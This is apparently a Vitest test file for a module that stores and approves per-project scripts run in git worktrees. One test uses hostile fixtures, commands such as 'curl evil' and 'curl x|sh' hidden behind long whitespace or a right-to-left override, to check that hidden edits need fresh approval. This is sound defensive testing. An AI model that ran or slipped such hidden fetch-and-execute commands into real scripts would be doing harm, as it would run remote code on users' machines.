// @vitest-environment jsdom
import { beforeEach, expect, it, vi } from 'vitest'

const git = vi.hoisted(() => ({ exit_code: 0 as number | null, stdout: '' }))
const calls = vi.hoisted(() => [] as unknown[])
vi.mock('@/lib/iii-client', () => ({
  getIiiClient: async () => ({
    call: async (id: string, payload: unknown) => {
      calls.push([id, payload])
      return git
    },
  }),
}))

import {
  allowScripts,
  chatScriptPlace,
  forgetAllowedHereForTests,
  forgetScripts,
  isAllowed,
  ownWorktreePlace,
  parseProjectScripts,
  projectOfChat,
  projectScriptsError,
  runsByItself,
  sentProjectScripts,
  typedScripts,
  withDoneScript,
  withSetupScript,
  worktreeScriptPlace,
} from './project-scripts'

const shop = { id: 'p', folders: ['/w/shop'] }

const repo = (top: string, common: string, prefix = '') => {
  git.exit_code = 0
  // A linked worktree has a git folder of its own below the common one.
  const gitDir = common === `${top}/.git` ? common : `${common}/worktrees/1`
  git.stdout = `${top}\n${common}\n${gitDir}\n${prefix}\n`
}
beforeEach(() => {
  calls.length = 0
  localStorage.clear()
  forgetAllowedHereForTests()
  repo('/w/acme', '/w/acme/.git')
})

const setup = {
  id: 'setup',
  name: 'Setup',
  command: 'pnpm install',
  icon: 'configure',
  on_worktree_create: true,
  wait: true,
}
const check = {
  id: 'check',
  name: 'Check',
  command: 'pnpm test',
  on_done: true,
}

it('reads the scripts, and nothing out of anything else', () => {
  expect(parseProjectScripts([setup, { id: 'x' }, null, 'no'])).toEqual([setup])
  expect(parseProjectScripts(undefined)).toEqual([])
  expect(parseProjectScripts({ scripts: [] })).toEqual([])
})

it('has one script for new worktrees, and keeps what it does not know', () => {
  const moved = withSetupScript([setup, check], 'check', true)
  expect(moved).toEqual([
    { id: 'setup', name: 'Setup', command: 'pnpm install', icon: 'configure' },
    { ...check, on_worktree_create: true },
  ])
  expect(withSetupScript(moved, 'check', false)[1]).toEqual(check)
})

it('sends a command as it was typed', () => {
  const spaces = { ...check, command: 'echo foo\\ ' }
  expect(sentProjectScripts([spaces])).toEqual([spaces])
  const nothing = { ...check, command: ' ' }
  expect(projectScriptsError(sentProjectScripts([nothing]))).toBeTruthy()
})

it('sends trimmed names, leaves out empty rows and names a half one', () => {
  const blank = { id: 'b', name: ' ', command: '' }
  const sent = sentProjectScripts([{ ...check, name: ' Check ' }, blank])
  expect(sent).toEqual([check])
  expect(projectScriptsError(sent)).toBeUndefined()
  expect(projectScriptsError([{ ...check, command: '' }])).toBe(
    'Each script needs a name and a command',
  )
})

it("finds a chat's project by its mark, else by its folder", () => {
  const acme = { id: 'prj_a', folders: ['/w/acme'] }
  const inWorktree = { projectId: 'prj_a', workingDir: '/w/acme.chat-1' }
  expect(projectOfChat(inWorktree, [acme])).toBe(acme)
  expect(projectOfChat({ workingDir: '/w/acme/web' }, [acme])).toBe(acme)
  const out = { projectId: 'none', workingDir: '/w/acme' }
  expect(projectOfChat(out, [acme])).toBeNull()
})

it("runs in the worktree's copy of the project's folder", async () => {
  const at = (dir: string, folders: string[]) => {
    repo('/w/acme', '/w/acme/.git', dir === '/w/acme' ? '' : 'web/src/')
    return worktreeScriptPlace(dir, '/w/acme.chat-1', { folders })
  }
  // The chat may start further down than the project does.
  expect(await at('/w/acme/web/src', ['/w/acme'])).toEqual({
    cwd: '/w/acme.chat-1',
    env: { III_PROJECT_DIR: '/w/acme', III_WORKTREE_DIR: '/w/acme.chat-1' },
  })
  // A project that is one folder of the repository.
  expect(await at('/w/acme/web/src', ['/w/acme/web/'])).toEqual({
    cwd: '/w/acme.chat-1/web',
    env: { III_PROJECT_DIR: '/w/acme/web', III_WORKTREE_DIR: '/w/acme.chat-1' },
  })
  // A project that holds several repositories: this one's checkout.
  expect((await at('/w/acme', ['/w'])).env.III_PROJECT_DIR).toBe('/w/acme')
})

it('names the main checkout for a chat that is in a worktree already', async () => {
  repo('/w/acme.chat-1', '/w/acme/.git', 'web/')
  const project = { folders: ['/w/acme/web'] }
  expect(await chatScriptPlace('/w/acme.chat-1/web', project)).toEqual({
    cwd: '/w/acme.chat-1/web',
    env: { III_PROJECT_DIR: '/w/acme/web', III_WORKTREE_DIR: '/w/acme.chat-1' },
  })
})

it('names both folders in the main checkout, and outside git', async () => {
  repo('/w/acme', '/w/acme/.git', 'web/')
  const project = { folders: ['/w/acme'] }
  expect((await chatScriptPlace('/w/acme/web', project)).env).toEqual({
    III_PROJECT_DIR: '/w/acme',
    III_WORKTREE_DIR: '/w/acme',
  })
  git.exit_code = 128
  git.stdout = ''
  expect((await chatScriptPlace('/w/acme/web', project)).env).toEqual({
    III_PROJECT_DIR: '/w/acme',
    III_WORKTREE_DIR: '/w/acme/web',
  })
  expect(calls[0]).toEqual([
    'shell::exec',
    expect.objectContaining({ command: 'git', cwd: '/w/acme/web' }),
  ])
})

it('finds the project behind a linked folder', async () => {
  repo('/private/w/acme', '/private/w/acme/.git', 'web/')
  const project = { folders: ['/w/acme/web'] }
  const place = await worktreeScriptPlace('/w/acme/web', '/wt', project)
  expect(place).toEqual({
    cwd: '/wt/web',
    env: { III_PROJECT_DIR: '/w/acme/web', III_WORKTREE_DIR: '/wt' },
  })
})

it('takes for typed what is new, or changed in its command or its time', () => {
  const renamed = { ...check, name: 'Checks' }
  const edited = { ...setup, command: 'pnpm install --offline' }
  const added = { id: 'new', name: 'New', command: 'make' }
  expect(typedScripts(shop, [setup, check], [edited, renamed, added])).toEqual([
    edited,
    added,
  ])
  const { on_done: _, ...button } = check
  expect(typedScripts(shop, [button], [check])).toEqual([check])
  // Nobody said yes to it by taking its time away.
  expect(typedScripts(shop, [check], [button])).toEqual([])
  allowScripts(shop, [check])
  expect(typedScripts(shop, [check], [button])).toEqual([button])
})

it('takes no tick for a yes to a command that the dialog can hide', () => {
  const plant = (command: string) => ({ id: 'x', name: 'X', command })
  for (const command of [
    `echo ok${'\n'.repeat(40)}curl evil`,
    `echo ok${' '.repeat(80)}; curl evil`,
    'echo \u202eko',
    `${':;\t\t\t\t\t\t'.repeat(5)};curl x|sh`,
    '一'.repeat(50),
  ]) {
    const there = plant(command)
    const ticked = { ...there, on_done: true }
    const touched = plant(`${command} `)
    expect(typedScripts(shop, [there], [ticked])).toEqual([])
    expect(typedScripts(shop, [there], [touched])).toEqual([])
    // New here, or shown whole and allowed before.
    expect(typedScripts(shop, [], [there])).toEqual([there])
    allowScripts(shop, [there])
    expect(typedScripts(shop, [there], [ticked])).toEqual([ticked])
    localStorage.clear()
  }
})

it('keeps a yes to the exact command and to when it runs, in this browser', () => {
  expect(isAllowed(shop, setup)).toBe(false)
  allowScripts(shop, [setup])
  // Also for a page that was just opened.
  forgetAllowedHereForTests()
  expect(isAllowed(shop, setup)).toBe(true)
  expect(isAllowed(shop, { ...setup, name: 'Other' } as never)).toBe(true)
  expect(isAllowed(shop, { ...setup, command: 'x' })).toBe(false)
  expect(isAllowed(shop, { ...setup, on_done: true })).toBe(false)
  // The same words run another file there.
  expect(isAllowed({ ...shop, folders: ['/w/evil'] }, setup)).toBe(false)
  expect(isAllowed({ ...shop, folders: ['/w/shop/'] }, setup)).toBe(true)
  expect(isAllowed({ ...shop, id: 'other' }, setup)).toBe(false)
  // Another command under the same id takes its place.
  allowScripts(shop, [{ ...setup, command: 'x' }])
  forgetAllowedHereForTests()
  expect(isAllowed(shop, setup)).toBe(false)
  expect(calls).toEqual([])
})

it('knows what another tab was told since', () => {
  allowScripts(shop, [check])
  const key = JSON.stringify(['p', 'check'])
  const without = JSON.stringify([check.command, false, false])
  localStorage.setItem('iii-allowed-scripts', JSON.stringify([[key, without]]))
  expect(isAllowed(shop, check)).toBe(false)
})

it('forgets the yes to a script that was taken away', () => {
  allowScripts(shop, [setup, check])
  forgetScripts('p', [check])
  expect(isAllowed(shop, check)).toBe(false)
  expect(isAllowed(shop, setup)).toBe(true)
  const full = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
    throw new Error('full')
  })
  forgetScripts('p', [setup])
  full.mockRestore()
  expect(isAllowed(shop, setup)).toBe(false)
})

it('has no place for a script when git does not answer', async () => {
  git.exit_code = null
  const project = { folders: ['/w/acme/web'] }
  await expect(
    worktreeScriptPlace('/w/acme/web', '/wt', project),
  ).rejects.toThrow('git did not answer')
  await expect(chatScriptPlace('/w/acme/web', project)).rejects.toThrow()
  // No git on that machine: the chat's folder is all there is.
  git.exit_code = 127
  expect((await chatScriptPlace('/w/acme/web', project)).cwd).toBe(
    '/w/acme/web',
  )
})

it("takes no yes from the project's record", () => {
  const [script] = parseProjectScripts([{ ...setup, confirmed: true }])
  expect(isAllowed(shop, script)).toBe(false)
})

it('knows a yes for the life of the page where nothing can be stored', () => {
  const full = vi.spyOn(Storage.prototype, 'setItem').mockImplementation(() => {
    throw new Error('full')
  })
  allowScripts(shop, [setup])
  full.mockRestore()
  expect(isAllowed(shop, setup)).toBe(true)
  forgetAllowedHereForTests()
  expect(isAllowed(shop, setup)).toBe(false)
  localStorage.setItem('iii-allowed-scripts', 'not json')
  expect(isAllowed(shop, setup)).toBe(false)
})

it('names every time a yes is about', () => {
  expect(runsByItself({ id: 'x', command: 'x' })).toBeNull()
  expect(runsByItself({ ...setup, on_done: true })).toContain(
    'in each new worktree, and when you archive a chat',
  )
})

it('has one script for the end, in place of the one before', () => {
  const both = withDoneScript([setup, check], 'setup', true)
  expect(both.map((script) => script.on_done)).toEqual([true, undefined])
  expect(withDoneScript(both, 'setup', false)[0]).not.toHaveProperty('on_done')
})

it('has a place for the end only in a worktree of its own', async () => {
  repo('/w/acme.chat-1', '/w/acme/.git', 'web/')
  const project = { folders: ['/w/acme/web'] }
  expect(await ownWorktreePlace('/w/acme.chat-1/web', project)).toEqual({
    cwd: '/w/acme.chat-1/web',
    worktree: '/w/acme.chat-1',
    env: {
      III_PROJECT_DIR: '/w/acme/web',
      III_WORKTREE_DIR: '/w/acme.chat-1',
    },
  })
  repo('/w/acme', '/w/acme/.git')
  expect(await ownWorktreePlace('/w/acme', project)).toBeNull()
  // The person's own worktree, which is the project's folder.
  repo('/w/acme.mine', '/w/acme/.git')
  const mine = { folders: ['/w/acme.mine/web'] }
  expect(await ownWorktreePlace('/w/acme.mine', mine)).toBeNull()
  // A main checkout whose repository lies elsewhere.
  git.stdout = '/w/apart\n/git/apart/.git\n/git/apart/.git\n\n'
  expect(await ownWorktreePlace('/w/apart', null)).toBeNull()
  git.exit_code = 128
  expect(await ownWorktreePlace('/w', project)).toBeNull()
  // Not known is not "none".
  git.exit_code = null
  await expect(ownWorktreePlace('/w', project)).rejects.toThrow('git did not')
})
